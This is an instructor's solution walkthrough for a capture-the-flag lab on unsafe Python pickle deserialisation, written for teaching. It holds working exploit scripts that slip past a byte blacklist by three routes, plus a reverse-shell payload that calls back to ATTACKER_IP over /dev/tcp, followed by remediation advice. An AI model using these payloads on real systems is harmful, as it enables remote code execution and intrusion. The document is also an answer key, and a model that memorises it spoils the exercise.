# Pickle Bomb — Instructor Solution & Walkthrough

> Spoilers. For instructors / authors only. Keep out of the player bundle.

---

## Finding summary

| Field | Value |
|---|---|
| **Vulnerability** | Insecure deserialisation of untrusted data (`pickle.loads`) |
| **CWE** | CWE-502: Deserialization of Untrusted Data |
| **Severity** | Critical (unauthenticated RCE) |
| **Affected component** | `POST /api/session/restore` in `app/app.py` |
| **Attack vector** | Attacker-supplied base64 pickle in the `token` field |
| **Impact** | Arbitrary code execution as the `stackly` service user; flag disclosure via `$FLAG`; reverse shell |
| **Root cause** | Untrusted input passed to `pickle.loads`; "defence" is a byte-level blacklist (`b'cos'`) |

---

## Why it's exploitable

`pickle.loads` reconstructs arbitrary objects by executing opcodes. When an
object defines `__reduce__`, unpickling calls `callable(*args)` with
attacker-chosen values. The classic primitive:

```python
class E:
    def __reduce__(self):
        return (os.system, ("id",))
```

The only guard is:

```python
BLACKLIST = [b"cos"]
```

This rejects any token whose **raw bytes** contain `b'cos'`. In a protocol-0
stream, `GLOBAL os system` renders literally as `c` `os\n` `system\n` → the
bytes `cos…`. So the blacklist blocks the single most copy-pasted payload on
the internet — and nothing else.

---

## The blocked (naive) attempt

The payload from every tutorial. **This one is correctly rejected (403):**

```python
raw = b"cos\nsystem\n(S'id'\ntR."     # contains b'cos'
```

Teaching point: students should hit this wall first, then reason about *why*
`cos` appears and how to make the same semantic call without those bytes.

---

## Bypass A — GLOBAL with a different module name

`os.system` is literally the same function object as `posix.system` on Linux
(`nt.system` on Windows). Referencing the module by its real backing name
avoids `b'cos'`:

```python
import base64, pickle, requests

raw = b"cposix\nsystem\n(S'id'\ntR."     # 'cposix' — no 'cos' substring
tok = base64.b64encode(raw).decode()
r = requests.post("http://TARGET:5000/api/session/restore", json={"token": tok})
print(r.json())
```

Teaching point: blacklisting a *name* never covers aliases/synonyms.

---

## Bypass B — INST opcode (reads the flag directly)

The `i` (INST) opcode is `i<module>\n<callable>\n`; it pops the mark-delimited
stack args and calls `callable(*args)`. Starting with `i` gives bytes `ios…`,
not `cos`. Here we call `os.getenv('FLAG')` and the value is echoed back in the
response `state`, so no outbound connection is needed — ideal for a strictly
air-gapped classroom:

```python
import base64, pickle, requests

# push 'FLAG' as an arg, then INST os.getenv  ->  os.getenv('FLAG')
raw = b"(S'FLAG'\nios\ngetenv\n."
tok = base64.b64encode(raw).decode()
r = requests.post("http://TARGET:5000/api/session/restore", json={"token": tok})
print(r.json()["state"])        # -> CMC{...}
```

---

## Bypass C — STACK_GLOBAL (protocol ≥ 4)

`STACK_GLOBAL` (`\x93`, introduced in **protocol 4** — note: *not* protocol 2)
pops the module and name as two separate strings pushed earlier, so `os` is
never adjacent to a `c`. `pickle` emits it automatically at protocol 4+:

```python
import base64, pickle, requests, os

class Flag:
    def __reduce__(self):
        return (os.getenv, ("FLAG",))

raw = pickle.dumps(Flag(), protocol=4)      # no 'cos' bytes
tok = base64.b64encode(raw).decode()
r = requests.post("http://TARGET:5000/api/session/restore", json={"token": tok})
print(r.json()["state"])        # -> CMC{...}
```

Teaching point: the *same* `os.getenv` reference is blocked at protocol 0–2
(text `GLOBAL` → `cos`) but sails through at protocol 4 (`STACK_GLOBAL`). The
blacklist depends on an encoding detail the attacker fully controls.

---

## Reverse-shell variant (interactive RCE)

For sites where you want a shell rather than a one-shot read. Start a listener
on the attacker box, then fire a protocol-4 payload (avoids `b'cos'`):

```bash
# attacker
nc -lvnp 4444
```

```python
import base64, pickle, requests, os

LHOST, LPORT = "ATTACKER_IP", 4444
cmd = f"sh -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"

class Shell:
    def __reduce__(self):
        return (os.system, (f"/bin/bash -c '{cmd}'",))

raw = pickle.dumps(Shell(), protocol=4)     # STACK_GLOBAL, no 'cos'
tok = base64.b64encode(raw).decode()
requests.post("http://TARGET:5000/api/session/restore", json={"token": tok})
```

Then in the caught shell: `echo "$FLAG"`.

> If you run the lab on the `internal: true` network (see docker-compose.yml),
> the reverse shell can't reach out — use Bypass B/C instead. The default
> bridge network allows the reverse shell for cohorts practising that skill.

---

## Verifying the whole chain

`tests/verify.py` runs the legitimate flow, confirms the canonical payload is
blocked, and exercises all three bypass paths against a live instance:

```bash
docker compose up -d --build
python3 tests/verify.py        # expects: ALL CHECKS PASSED
```

---

## Root cause & remediation

**Root cause:** untrusted data is deserialised with `pickle`, which is a
code-execution format by design. A byte blacklist cannot fix this — the attack
surface is the deserialiser, not any particular byte pattern.

**Fix (in order of preference):**

1. **Don't pickle untrusted input.** Serialise session state as **JSON** (or
   another data-only format). JSON can't carry callables:
   ```python
   import json
   state = json.loads(raw)          # data only, no code paths
   ```
2. If a structured/typed format is needed, use a schema-validated option
   (e.g. Pydantic over JSON, or `msgpack` with `strict_map_key` and no custom
   object hooks).
3. **Integrity-protect** any token that must round-trip through the client:
   sign it server-side (HMAC with a server-only key) and reject unsigned or
   tampered tokens *before* parsing. (Signing alone still isn't a licence to
   pickle — combine with #1.)
4. Never rely on `find_class`/opcode blacklists as a primary control. A
   restrictive `pickle.Unpickler.find_class` allow-list is strictly better than
   a byte blacklist but is still fragile; prefer #1.

**Developer takeaway for the class:** "I filtered the bad payload" is not a
remediation for insecure deserialisation. The vulnerability is *using a
code-capable deserialiser on attacker input at all.*

---

## Suggested talking points / grading

- Can the student explain *why* `cos` appears and the opcode behind it?
- Did they find at least two independent bypass classes (name alias vs. opcode
  choice vs. protocol)?
- Can they state the correct fix without reaching for another blacklist?
- Stretch: have them write a hardened `find_class` allow-list and then discuss
  its residual risks.
